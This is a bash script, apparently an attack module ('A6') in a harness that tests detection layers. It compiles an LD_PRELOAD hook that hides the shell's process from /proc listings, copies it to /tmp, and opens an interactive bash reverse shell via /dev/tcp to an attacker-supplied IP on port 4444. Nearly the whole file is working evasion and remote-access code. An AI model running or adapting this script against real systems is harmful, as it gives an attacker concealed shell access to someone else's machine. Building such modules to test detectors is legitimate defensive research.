#!/bin/bash
# ============================================================================
# attacks/a6_preload.sh  --  A6: LD_PRELOAD /proc-hiding reverse shell
#
# Compiles attacks/hook.so (from a6_hook.c) if it is missing, then launches an
# interactive bash reverse shell to <ATTACKER_IP>:4444 with the hook library
# preloaded. The hook suppresses the shell's own PID from readdir() enumeration
# of /proc, so user-space scanners (D1) cannot see the offending process while
# kernel-side telemetry (strace D2, AppArmor D3, cgroup firewall D4, eBPF D5)
# remains fully effective.
#
# Usage: a6_preload.sh <ATTACKER_IP>   (port 4444, plain TCP)
# NOTE: No payload command hardcoded; Listener.py injects "echo PWNED_OK".
# ============================================================================
IP="${1:?Usage: a6_preload.sh <ATTACKER_IP>}"
PORT="${2:-4444}"

HERE="$(cd "$(dirname "$0")" && pwd)"
HOOK_SRC="${HERE}/a6_hook.c"
HOOK_SO="${HERE}/hook.so"

# Compile the shared object on demand.
if [ ! -f "$HOOK_SO" ] || [ "$HOOK_SRC" -nt "$HOOK_SO" ]; then
    gcc -shared -fPIC -O2 "$HOOK_SRC" -o "$HOOK_SO" -ldl || {
        echo "a6_preload.sh: failed to compile $HOOK_SO" >&2
        exit 1
    }
fi

# Also stage a copy in /tmp so cleanup trap has a canonical path.
cp -f "$HOOK_SO" /tmp/hook.so 2>/dev/null || true

exec env LD_PRELOAD="/tmp/hook.so" bash -i >& "/dev/tcp/${IP}/${PORT}" 0>&1
